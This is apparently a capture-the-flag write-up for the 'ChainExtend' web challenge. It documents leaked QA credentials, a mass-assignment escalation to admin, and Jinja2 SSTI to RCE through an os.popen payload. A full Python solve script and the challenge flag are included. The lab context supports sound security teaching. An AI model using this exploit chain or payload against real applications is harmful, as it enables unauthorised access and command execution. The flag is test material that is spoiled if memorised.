# ChainExtend

**Event:** RedReaper Qualification 2026
**Category:** web
**Flag:** `RxR{c1360a7f-a4d3-45e9-aa7d-20dae0db1f2a}`

---

A document-vault app behind a login. The staging notes are public, the QA account in them works,
a leftover internal endpoint lets a plain user crown itself admin, and the admin-only audit
feature renders a Jinja2 template server-side. That last part is a straight line from SSTI to RCE.

::: steps
### Find the exposed staging docs
The brief mentions staging documentation left out during an evacuation. The SPA loads
`/js/app.js` / `/js/config.js` and links a `/dev-portal/` page - "ChainExtend QA Staging and Crypt
Notes" - which hands over a sandbox login and names a service:

```
PATCH /api/internal/users/{id}/profile
```

The email on the page is Cloudflare-obfuscated in a `data-cfemail` attribute; XOR-decoding it
with its own first byte gives:

```
Email:              alice@vaultsync.io
Default Password:   Password123!
Primary Workspace:  Acme Corp (ws-acme-001)
Role:               user
```

### Log in and read the token
`POST /api/auth/login` returns an RS256 JWT (`sub`/`email`/`role`/`workspace_id`/`aud`/`iss`). The
hint about a "compromised cryptographic gatekeeper" had me reread this twice, but RS256 needs the
private key to forge, and I had none - so the token wasn't the way in. Back to the endpoint the
staging page had already advertised.

### Escalate with mass assignment
The leaked endpoint is authenticated but has **no role check**, and accepts the whole profile
object, `role` included:

```http
PATCH /api/internal/users/<my-id>/profile
{"name":"Alice","email":"alice@vaultsync.io","role":"admin"}
```

It returns the record with `role: admin` and the change sticks. A fresh login mints a token that
already claims admin - mass assignment on a route the frontend's own TODO said to remove before
production.

### Reach the audit runner
`/api/audit/report` is role-gated to admin/auditor, which is why the escalation mattered. The body
is camelCase - `{"documentId","template","format"}` - and a snake_case body gives a 400 that reads
like the fields are missing entirely rather than just misspelled.

### SSTI to RCE
`template` is rendered as Jinja2 server-side. `{{ 7*7 }}` -> `49` confirms it; from there:

```python
{{ lipsum.__globals__.os.popen('cat /run/secrets/flag').read() }}
```

`entrypoint.sh` writes the platform's `$FLAG` into `/run/secrets/flag` at boot, so that's where the
flag lives.
:::

::: pitfall
Sending the escalation PATCH without an `Authorization` header first gives a 401, which briefly
looks like a role wall. It isn't - the endpoint just needs *any* valid session, admin or not.
:::

::: spoiler Show the full solve script
```python title="solve.py"
import requests

BASE = "https://<instance>.redx.site"
CREDS = {"email": "alice@vaultsync.io", "password": "Password123!"}
DOC = "<any document id from GET /api/documents>"

s = requests.Session()

def login():
    j = s.post(BASE + "/api/auth/login", json=CREDS).json()
    s.headers["Authorization"] = "Bearer " + j["token"]
    return j["user"]["id"]

uid = login()

# leftover internal route: auth'd, but no role check and role is mass-assignable
s.patch(f"{BASE}/api/internal/users/{uid}/profile",
        json={"name": "Alice", "email": CREDS["email"], "role": "admin"})

login()  # new JWT now carries role=admin

def render(tmpl):
    r = s.post(BASE + "/api/audit/report",
               json={"documentId": DOC, "template": tmpl, "format": "text"})
    return r.json()["rendered"]

print(render("{{ 7*7 }}"))                                       # 49
print(render("{{ lipsum.__globals__.os.popen('cat /run/secrets/flag').read() }}"))
```
:::

::: note
Once RCE landed, a listing showed the RS256 signing keys sitting readable in `/app/keys` - by
then unnecessary, since the audit template already had the flag. The page also carries a
`Verified flag: RxR{R4lly_i_g0t_187_kdn4h}` banner string; the challenge id baked right into it is
the tell that it's planted bait, not the flag.
:::

## Flag

```
RxR{c1360a7f-a4d3-45e9-aa7d-20dae0db1f2a}
```

The flag belongs to the container it's read on - `$FLAG` regenerates per instance, so this is the
value the instance I held returned.
